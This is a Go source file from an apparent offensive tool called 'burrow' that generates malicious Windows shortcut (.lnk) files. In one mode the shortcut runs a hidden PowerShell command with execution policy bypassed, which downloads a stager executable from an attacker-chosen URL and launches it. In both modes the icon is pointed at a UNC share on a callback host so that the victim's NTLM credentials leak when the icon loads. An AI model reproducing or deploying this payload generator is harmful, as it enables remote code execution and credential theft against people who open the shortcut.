package payload

import (
	"encoding/binary"
	"fmt"
)

func generateLNK(cfg Config) ([]byte, error) {
	if cfg.Server != "" {
		return generateLNKExecute(cfg)
	}
	return generateLNKCapture(cfg)
}

func generateLNKExecute(cfg Config) ([]byte, error) {
	args := buildAgentArgs(cfg)
	dl := cfg.Download
	psCmd := fmt.Sprintf(
		`$p=$env:TEMP+'\\burrow_stager.exe';[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12;(New-Object Net.WebClient).DownloadFile('%s',$p);if (-not [String]::Equals((Get-FileHash -Algorithm SHA256 -LiteralPath $p).Hash,'%s',[System.StringComparison]::OrdinalIgnoreCase)){Remove-Item -LiteralPath $p -Force;exit 1};Start-Process $p -ArgumentList '-c','%s' -WindowStyle Hidden`,
		dl, cfg.DownloadSHA256, args,
	)
	arguments := fmt.Sprintf(`/C "powershell -ExecutionPolicy Bypass -NoProfile -NonInteractive -WindowStyle Hidden -Command \"%s\""`, psCmd)
	iconPath := ""
	if cfg.Callback != "" {
		host := cfg.Callback
		for i, c := range cfg.Callback {
			if c == ':' {
				host = cfg.Callback[:i]
				break
			}
		}
		iconPath = fmt.Sprintf("\\\\%s\\share\\icon.ico", host)
	}
	return buildLNK(arguments, iconPath)
}

func generateLNKCapture(cfg Config) ([]byte, error) {
	host := cfg.Callback
	for i, c := range cfg.Callback {
		if c == ':' {
			host = cfg.Callback[:i]
			break
		}
	}
	iconPath := fmt.Sprintf("\\\\%s\\share\\icon.ico", host)
	return buildLNK("/C exit", iconPath)
}

func buildLNK(arguments, iconPath string) ([]byte, error) {
	buf := make([]byte, 0, 1024)

	buf = append(buf, 0x4C, 0x00, 0x00, 0x00)
	buf = append(buf, 0x01, 0x14, 0x02, 0x00)
	buf = append(buf, 0x00, 0x00, 0x00, 0x00)
	buf = append(buf, 0xC0, 0x00, 0x00, 0x00)
	buf = append(buf, 0x00, 0x00, 0x00, 0x46)

	// HasArguments=0x400 | HasIconLocation=0x40 | IsUnicode=0x80 | EnableTargetMetadata=0x2000
	buf = binary.LittleEndian.AppendUint32(buf, 0x000024C0)

	buf = binary.LittleEndian.AppendUint32(buf, 0x00000020) // Archive
	buf = append(buf, make([]byte, 32)...)
	buf = binary.LittleEndian.AppendUint32(buf, 0) // FileSize
	buf = binary.LittleEndian.AppendUint32(buf, 0) // IconIndex
	buf = binary.LittleEndian.AppendUint32(buf, 0) // ShowCommand: SW_HIDE
	buf = binary.LittleEndian.AppendUint16(buf, 0) // HotKey
	buf = binary.LittleEndian.AppendUint16(buf, 0) // Reserved1
	buf = binary.LittleEndian.AppendUint32(buf, 0) // Reserved2
	buf = binary.LittleEndian.AppendUint32(buf, 0) // Reserved3

	buf = binary.LittleEndian.AppendUint16(buf, 0) // IDListSize = 0

	// StringData: Arguments
	argsUTF16 := stringToUTF16LE(arguments + "\x00")
	buf = binary.LittleEndian.AppendUint16(buf, uint16(len(argsUTF16)))
	buf = append(buf, argsUTF16...)

	// StringData: IconLocation
	if iconPath != "" {
		iconUTF16 := stringToUTF16LE(iconPath + "\x00")
		buf = binary.LittleEndian.AppendUint16(buf, uint16(len(iconUTF16)))
		buf = append(buf, iconUTF16...)
	}

	buf = binary.LittleEndian.AppendUint32(buf, 0) // ExtraData terminator

	return buf, nil
}

func stringToUTF16LE(s string) []byte {
	result := make([]byte, 0, len(s)*2)
	for _, r := range s {
		if r > 0xFFFF {
			r = 0xFFFD
		}
		result = binary.LittleEndian.AppendUint16(result, uint16(r))
	}
	return result
}
